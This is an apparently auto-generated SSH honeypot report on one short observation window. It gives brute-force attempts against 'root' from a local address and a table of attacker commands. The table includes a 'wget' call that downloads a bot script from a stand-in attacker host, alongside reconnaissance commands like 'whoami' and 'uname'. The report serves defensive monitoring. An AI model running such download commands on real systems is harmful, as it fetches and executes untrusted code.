# SSH Honeypot Threat Intelligence Report
**Generated:** 2026-12-30 19:31 UTC  
**Observation Window:** `2026-12-30T17:14:09.083852+00:00` to `2026-12-30T17:39:02.948462+00:00`

---

## 1. Executive Summary
| Metric | Count |
| :--- | :--- |
| **Total Enriched Events** | 14 |
| **Unique Source IPs** | 1 |
| **Brute-Force Login Attempts** | 3 |
| **Post-Exploitation Commands** | 11 |

---

## 2. Top Attacker IPs (IOCs)
| Source IP | Country | ISP | AbuseIPDB Score | Total Events |
| :--- | :--- | :--- | :--- | :--- |
| `127.0.0.1` | LOCAL | Private or Local | 0/100 | 14 |

### Geographic Distribution
![Top Attacker Countries](charts/top_countries.png)

---

## 3. Credential Stuffing & Brute-Force Analysis
**Top 5 Targeted Usernames:** `root` (3)

![Top Attempted Passwords](charts/top_passwords.png)

---

## 4. MITRE ATT&CK Mapping & Post-Exploitation Commands
![MITRE ATT&CK Breakdown](charts/mitre_breakdown.png)

### Most Frequent Attacker Commands
| Command | Count |
| :--- | :--- |
| `whoami` | 2 |
| `uname` | 2 |
| `wget [http://evil.example/bot.sh]` | 1 |
| `uname -a` | 1 |
| `help` | 1 |
| `port` | 1 |
| `ane` | 1 |
| `ls` | 1 |
| `cat deploy.sh` | 1 |
